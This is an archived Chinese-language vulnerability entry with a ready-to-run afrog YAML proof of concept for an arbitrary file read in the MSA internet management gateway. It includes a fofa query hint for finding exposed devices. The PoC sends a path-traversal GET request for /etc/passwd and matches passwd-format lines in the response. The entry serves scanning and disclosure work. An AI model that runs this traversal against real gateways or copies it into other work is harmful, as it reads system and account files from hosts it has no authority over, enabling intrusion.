---
title: 'msa-gateway-read-file: MSA 互联网管理网关 msa 任意文件下载漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: MSA互联网管理网关msa
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/msa-gateway-read-file.yaml
biupoc_url: https://poc.biu.life/ti/8u5rqb-Scr_rJKsNsXP7L61tuvmnxpHWLgilko17huhoz-XUQ2QqGu1a-Qta6Q6fBHe44eczN9JluTYZZPJs4NPZ212MAtDjCp9eG7c5aVYSabRgom5R0MjQBzQCg9A1qFQDQ1H7XOg
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/MSA-%E4%BA%92%E8%81%94%E7%BD%91%E7%AE%A1%E7%90%86%E7%BD%91%E5%85%B3-msa-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/1512.html
- https://www.ddpoc.com/DVB-2021-381.html
- https://github.com/Threekiii/Awesome-POC
- https://cn-sec.com/archives/3872507.html
- https://www.ddosi.org/vulnerability-wiki/
---

# msa-gateway-read-file: MSA 互联网管理网关 msa 任意文件下载漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/8u5rqb-Scr_rJKsNsXP7L61tuvmnxpHWLgilko17huhoz-XUQ2QqGu1a-Qta6Q6fBHe44eczN9JluTYZZPJs4NPZ212MAtDjCp9eG7c5aVYSabRgom5R0MjQBzQCg9A1qFQDQ1H7XOg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：MSA互联网管理网关msa
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

MSA 互联网管理网关存在任意文件读取漏洞，攻击者通过漏洞可以读取服务器任意文件fofa: 互联网管理网关

## PoC

```yaml
id: msa-gateway-read-file

info:
  name: MSA 互联网管理网关 msa 任意文件下载漏洞
  author: zan8in
  severity: high
  description: |-
    MSA 互联网管理网关存在任意文件读取漏洞，攻击者通过漏洞可以读取服务器任意文件
    fofa: 互联网管理网关
  reference:
    - http://wiki.peiqi.tech/wiki/iot/MSA/MSA%20%E4%BA%92%E8%81%94%E7%BD%91%E7%AE%A1%E7%90%86%E7%BD%91%E5%85%B3%20msa%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html

rules:
  r0:
    request:
      method: GET
      path: /msa/../../../../etc/passwd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_msa-gateway-read-file-msa-互联网管理网关-msa-任意文件下载漏洞.yaml`](../../pocs/2025/2025_msa-gateway-read-file-msa-互联网管理网关-msa-任意文件下载漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/msa-gateway-read-file.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/MSA-%E4%BA%92%E8%81%94%E7%BD%91%E7%AE%A1%E7%90%86%E7%BD%91%E5%85%B3-msa-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/1512.html
- https://www.ddpoc.com/DVB-2021-381.html
- https://github.com/Threekiii/Awesome-POC
- https://cn-sec.com/archives/3872507.html
- https://www.ddosi.org/vulnerability-wiki/
